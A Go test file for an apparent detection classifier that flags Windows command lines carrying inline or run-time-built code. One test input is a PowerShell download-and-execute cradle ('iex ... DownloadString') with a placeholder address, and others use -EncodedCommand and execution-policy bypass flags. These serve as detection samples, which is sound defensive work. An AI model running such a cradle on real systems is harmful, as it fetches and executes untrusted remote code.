package classify

import "testing"

func TestGivenCodeWindows(t *testing.T) {
	const ps = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	for _, c := range []struct {
		image, cmd string
		given      bool
	}{
		{ps, `powershell.exe -NoProfile -File C:\Users\me\backup.ps1`, false},
		{ps, `powershell.exe -ExecutionPolicy Bypass -File C:\Users\me\backup.ps1`, false},
		{ps, `powershell.exe -Command "Copy-Item a b"`, true},
		{ps, `powershell.exe -c "Copy-Item a b"`, true},
		{ps, `powershell.exe -EncodedCommand ZQBjAGgAbwA=`, true},
		{ps, `powershell.exe -NoProfile Copy-Item a b`, true}, // (a bare word is its -Command)
		{ps, `powershell.exe`, false},                         // (typed into it)
		{`C:\Windows\System32\cmd.exe`, `cmd.exe /c C:\Users\me\backup.bat`, true},
		{`C:\Windows\System32\cmd.exe`, `cmd.exe`, false},
		{`C:\Windows\System32\wscript.exe`, `wscript.exe C:\Users\me\backup.vbs`, false},
		{`C:\Python312\python.exe`, `python.exe -c "import shutil"`, true},
		{`C:\Python312\python.exe`, `python.exe C:\Users\me\backup.py`, false},
	} {
		if got := GivenCode(c.image, c.cmd); got != c.given {
			t.Errorf("GivenCode(%s, %q) = %v, want %v", c.image, c.cmd, got, c.given)
		}
	}
	if CodeHost(`C:\Windows\System32\mshta.exe`) || CodeHost(`C:\Windows\System32\rundll32.exe`) || !CodeHost(ps) {
		t.Error("mshta and rundll32 aren't code hosts; PowerShell is")
	}
	if m := BuiltAtRunTime(ps, "powershell.exe -c \"iex (New-Object Net.WebClient).DownloadString('x')\""); m == "" {
		t.Error("a download run as code is built at run time")
	}
	if m := BuiltAtRunTime(ps, "powershell.exe -c \"Copy-Item `\"a b`\" c\""); m != "" {
		t.Errorf("PowerShell's escape character is no sign: %q", m)
	}
}
